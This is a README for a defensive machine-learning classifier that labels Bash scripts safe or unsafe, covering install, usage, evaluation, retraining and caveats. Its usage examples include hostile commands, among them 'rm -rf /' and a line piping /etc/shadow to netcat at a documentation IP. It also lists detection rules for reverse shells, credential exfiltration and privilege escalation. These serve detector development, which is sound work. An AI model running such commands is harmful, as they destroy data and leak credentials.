# bash-classifier

ML classifier that labels **Bash scripts safe / unsafe**, with a deterministic
rule-based short-circuit for the irrefutable cases. Built for **defensive** security
research — triage, CI gates, honeypot/IR tooling.

📖 **New here?** [Install](#install) · [Use it](#use) · or read the full
[documentation](docs/INDEX.md).

> ⚠️ **Defensive tool.** This repository ships **no live malware**. The example attack
> payloads in the synthetic datasets use documentation-range IPs and are for training a
> detector. Real malware corpora are referenced, not redistributed — see
> [`dataset/real/README.md`](dataset/real/README.md) and `SECURITY.md`.

## What it is

A **two-stage** classifier behind one `predict(content) -> dict` contract:

1. A **line-expert** scores each *statement* of a script independently
   (HistGradientBoosting + LogisticRegression over char/word n-grams + structural + AST
   features).
2. An **aggregator** decides over the per-line score distribution (max, mean, fractions
   over thresholds, rule hits …).

This two-stage design fixes the multi-line **dilution** blind spot that a single
whole-script model has — one malicious line hidden inside a long benign script — because
the line-expert sees that line on its own instead of averaging it away.

On top of the ML, a small set of **critical rules** — high-precision regex patterns
(destructive `rm -rf /`, `mkfs`/`dd` on a disk, reverse shells, `curl … | sh`, credential
exfil, persistence, privesc, setuid backdoors) — short-circuit to **unsafe**. Each rule is
validated to **0 false positives on 17k+ real benign commands**, with light de-obfuscation
and a ReDoS-safe matcher.

## Install

```bash
git clone https://github.com/rivoluzione-informatica/bash-classifier && cd bash-classifier
python -m venv .venv && . .venv/bin/activate
pip install -e ".[dev]"      # runtime deps are pure-ML: scikit-learn, numpy, scipy, joblib
```

> The shipped model is a scikit-learn pickle, so scikit-learn is pinned to the **exact**
> version that serialized it (`scikit-learn==1.6.0`). scikit-learn does not support loading
> a pickle with any other version (it warns with `InconsistentVersionWarning` and results may
> be wrong). Don't change the pin unless you rebuild the model (see [Modify](#modify--retrain)).

## Use

The **deployed two-stage bundle ships inside the package** (`bash_classifier/data/`:
`model_two_stage.pkl` + `two_stage_manifest.json`), so the classifier works **out of the
box** for both `git clone` and `pip install` — no training step.

```bash
echo 'ls -la | grep foo'             | python -m bash_classifier   # -> safe
echo 'rm -rf / --no-preserve-root'   | python -m bash_classifier   # -> unsafe
bash-classifier path/to/script.sh                                  # classify a file
```

```python
from bash_classifier import TwoStageClassifier

clf = TwoStageClassifier()                       # loads the bundled model (no args needed)
clf.predict("cat /etc/shadow | nc 10.0.0.1 1337")
# {
#   "label": "unsafe",
#   "confidence": 0.97,
#   "unsafe_probability": 0.97,
#   "threshold": 0.53,
#   "rule_short_circuit": {"category": "...", "confidence": 1.0, ...},  # None if ML-only
#   "n_statements": 1,
#   ...
# }
```

The bundle is **integrity-checked**: `TwoStageClassifier` verifies `model_two_stage.pkl`
against the SHA-256 in `two_stage_manifest.json` before loading. In dev you can skip it with
`ENFORCE_MODEL_INTEGRITY=false`.

## Evaluate

The headline contribution is a **50-case security scorecard** ordered by **security ROI**,
with a threat model correct for a *malicious-script* classifier: the high-ROI tiers are
malicious **actions** (destruction, exfil, reverse shells, persistence, privesc), and a
Tier-5 **FP-control** block asserts that normal shell syntax (pipes, globs, `$()`,
redirects) stays SAFE — the axis a memorizing model fails.

```bash
python tools/security_suite_50.py                 # scorecard per tier
pytest tests/integration/test_security_suite.py   # the same suite as a CI gate
```

To score the shipped model on your own labelled set, run `predict()` over it directly:

```python
import json
from bash_classifier import TwoStageClassifier

clf = TwoStageClassifier()
rows = [json.loads(l) for l in open("unseen_test.jsonl")]   # {"script_content": ..., "label": ...}
hits = sum(clf.predict(r["script_content"])["label"] == r["label"] for r in rows)
print(f"accuracy: {hits}/{len(rows)} = {hits/len(rows):.3f}")
```

## Modify / retrain

The shipped model is the recommended one; rebuild it only to retrain on new data or change
features. Rebuilding needs the external corpora wired up via `BASH_DATASETS_DIR` (see
[Datasets](#datasets)):

```bash
export BASH_DATASETS_DIR=/path/to/bash-datasets/data
python tools/build_two_stage_bundle.py            # -> bash_classifier/data/{model_two_stage.pkl,manifest}
```

`build_two_stage_bundle.py` trains the line-expert, fits the aggregator, tunes the
decision threshold, and **writes a fresh `two_stage_manifest.json` with the new SHA-256**
into `bash_classifier/data/` (replacing the bundled model) — so the integrity check keeps
matching your rebuilt bundle. The feature pipeline lives in
[`bash_classifier/core/features/`](bash_classifier/core/features/) and the critical rules in
[`bash_classifier/core/rules/critical.py`](bash_classifier/core/rules/critical.py); adding a
rule there is the safest way to harden a specific attack class (each must stay 0-FP — the
Tier-5 suite is your regression gate).

## Deploy

`TwoStageClassifier` is a self-contained, thread-safe predictor with no web/server
dependencies — embed it directly in a CLI, a CI gate, an IR pipeline, or a service:

```python
from bash_classifier import TwoStageClassifier

clf = TwoStageClassifier()                       # load once, reuse across requests
def is_unsafe(script: str) -> bool:
    return clf.predict(script)["label"] == "unsafe"
```

Deployment notes:

- **Integrity-pinned load.** The model + its manifest ship together inside the package
  (`bash_classifier/data/`); ship `ENFORCE_MODEL_INTEGRITY=true` (the default) so a
  tampered/swapped model is rejected at load time.
- **Threads pinned.** Importing the package pins `OMP/OPENBLAS/MKL/NUMEXPR_NUM_THREADS=1`
  (override via env) — single-sample inference gains nothing from intra-op parallelism and
  this keeps latency predictable inside a multi-threaded host.
- **Stable contract.** `predict()` always returns the same dict shape (`label`,
  `confidence`, `unsafe_probability`, `threshold`, `rule_short_circuit`, `n_statements`),
  so the response layer doesn't change when you retrain.
- **Pin parity.** The runtime sklearn pin (above) is what makes the pickle load; deploy
  with the same pinned environment the bundle was built on.

## Datasets

- **Shipped (synthetic / handcrafted / self-made):** `synthetic_dataset.jsonl`,
  `dataset/adversarial-*.jsonl`, `dataset/taglio4/`, `dataset/honest-bench-v2.jsonl`,
  `dataset/ci-injection.jsonl`, `unseen_*.jsonl`. These are what the model trains and is
  evaluated on.
- **Not shipped (real-derived):** `dataset/real/` — built locally, never redistributed.
  See [`dataset/real/README.md`](dataset/real/README.md).

### External datasets

Some evaluation/build tools read an external corpus repo (real human commands + technique
catalogs). It is **not vendored**; point an env var at it:

```bash
export BASH_DATASETS_DIR=/path/to/bash-datasets/data   # nl2bash, tldr, gtfobins, atomic, kypo …
export MB_AUTH_KEY=...                                  # optional: real malware via MalwareBazaar
# technique mining clones GTFOBins / atomic-red-team to /tmp (see tools/mine_techniques.py)
```

Attribution for all referenced sources is in [`NOTICE`](NOTICE).

## How it works (brief)

`statements()` splits a script; the line-expert scores each one; the aggregator summarizes
the score distribution (max, mean, fractions over thresholds, rule hits …) and decides
against a tuned threshold. A static de-obfuscation pass
(base64/hex/quote-insertion/backslash) runs before the rules so evasion variants still
match.

## Honest caveats

- **The FP problem is representational, not just data.** A purely lexical model memorizes
  its training tokens and over-fires on a corpus it never saw; scoring per-statement with
  intent features generalizes benignity better — the experiments in `docs/` quantify this.
- **Dual-use is a wall.** Commands whose malice is *semantic, not lexical*
  (`usermod -aG sudo`, `chmod 4755 /bin/bash`) don't separate from benign by static
  features without inflating FP. Closing that fully needs a dynamic (sandbox) signal.
- **Real-malware recall numbers are not trustworthy at n=6** — see `dataset/real/README.md`.
- **ML-only verdicts on short build/CI shell are a weak signal.** On 1548 shell units
  (Dockerfile `RUN` lines, CI steps, Makefile recipes, npm scripts, shell scripts) taken from
  553 commits of the maintainer's own repositories, the ML path labelled 95 units (6.1%) and
  74 commits (13.4%) `unsafe`. One of those units is a deliberately malicious test fixture
  (`curl ... | sh`), and it is the only unit the critical-rule path labelled. 58 of the 95 have
  no statement scoring 0.5 or more on the line-expert: the aggregator decides from script
  shape, because its training pools hold many short malicious chains and almost no short
  benign ones. Treat an `unsafe` label with `rule_short_circuit: None` on such input as low
  confidence.

## Documentation & tests

```bash
pytest -q          # green out of the box — the shipped two-stage bundle drives the
                   # model-dependent tests, including the security suite
```

**Full manual → [`docs/INDEX.md`](docs/INDEX.md):**
[architecture](docs/architecture.md) · [how it works](docs/how-it-works.md) ·
[API reference](docs/api.md) · [critical rules](docs/critical-rules.md) ·
[features](docs/features.md) · [datasets](docs/datasets.md) ·
[training/retraining](docs/training.md) · [evaluation](docs/evaluation.md).
Contributing: [`CONTRIBUTING.md`](CONTRIBUTING.md).

## License

MIT — see [`LICENSE`](LICENSE). Attribution for third-party data in [`NOTICE`](NOTICE).
